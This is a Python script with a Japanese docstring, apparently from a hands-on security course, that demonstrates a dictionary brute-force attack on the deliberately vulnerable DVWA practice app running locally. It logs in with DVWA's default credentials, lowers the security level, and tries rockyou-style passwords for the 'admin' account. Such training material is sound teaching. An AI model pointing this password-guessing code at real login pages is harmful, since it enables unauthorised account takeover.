"""
Stage 1: DVWA Brute Force (Low) の総当たり攻撃デモ。

標準ライブラリのみで書かれているので、Dockerの公式pythonイメージで
そのまま実行できます(pip installなど追加のセットアップは不要)。

ターゲットのユーザーIDは `admin` に固定しています。ブルートフォース攻撃は
一般的に「ユーザーIDは固定し、パスワードだけを総当たりする」形で行われます。
`admin` は多くのシステムに存在しがちな、最も価値の高い(=最初に狙われる)
デフォルトの管理者アカウント名だからです。

ワードリストには rockyou.txt (実際の漏洩パスワードから作られた、
ペネトレーションテストで世界的に使われる定番辞書)風のサンプルを使用します。
詳しくは wordlists/rockyou-sample.txt のコメントを参照してください。

デフォルトの wordlists/rockyou-sample.txt の代わりに、
本物のrockyou.txt(やその他の辞書ファイル)を使いたい場合は、
第1引数にファイルパスを渡してください:

    python brute_force.py /path/to/rockyou.txt

「ユーザーIDそのものも本当は分からないはずでは?」という続きの疑問には
enumerate_and_spray.py (Stage 2) で答えます。

注意: このスクリプトは2種類の別々の「ログイン」を扱っています。
  1. admin/password でのログイン(login.php) — これは攻撃ではなく前提条件。
     DVWAはどの脆弱性ページを見るにも事前ログインを要求するため、
     既知のアカウントで先に「建物に入る鍵」を借りているだけ。
  2. Brute Forceページ自体への総当たり(vulnerabilities/brute/) — これが本当の
     攻撃対象。DVWA全体のログインとは独立した、もう一つのミニログインフォームで、
     こちらのパスワードを本当は知らないという設定で総当たりする。

実行方法は handson/README.md を参照してください。
"""

import sys
import time
import urllib.error
from pathlib import Path

from dvwa_client import DvwaClient

BASE_URL = "http://host.docker.internal:4280"
TARGET_USER = "admin"
DEFAULT_WORDLIST_PATH = Path(__file__).parent / "wordlists" / "rockyou-sample.txt"


def load_wordlist(path):
    lines = Path(path).read_text(encoding="utf-8", errors="ignore").splitlines()
    return [line for line in lines if line and not line.startswith("#")]


def main():
    wordlist_path = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_WORDLIST_PATH
    wordlist = load_wordlist(wordlist_path)
    print(f"[*] ワードリスト: {wordlist_path} ({len(wordlist)}件)")

    client = DvwaClient(BASE_URL)

    print("[*] admin/password でログインし、セッションを確立します...")
    client.login("admin", "password")

    print("[*] このスクリプトのセッションを Security Level: Low に設定します...")
    client.set_security_level("low")

    print(f"[*] ユーザー '{TARGET_USER}' のパスワードを総当たりで探索します...")
    start = time.monotonic()
    for i, candidate in enumerate(wordlist, start=1):
        print(f"    [{i}/{len(wordlist)}] 試行中: {candidate}")
        if client.try_brute_login(TARGET_USER, candidate):
            elapsed = time.monotonic() - start
            print(f"[+] 発見: {candidate} ({i}回の試行, {elapsed:.1f}秒)")
            break
    else:
        elapsed = time.monotonic() - start
        print(f"[-] ワードリスト内には見つかりませんでした。({len(wordlist)}回の試行, {elapsed:.1f}秒)")


if __name__ == "__main__":
    try:
        main()
    except urllib.error.URLError as exc:
        print(f"[!] DVWAに接続できませんでした: {exc}")
        print("    'docker compose up -d' でDVWAが起動しているか確認してください。")
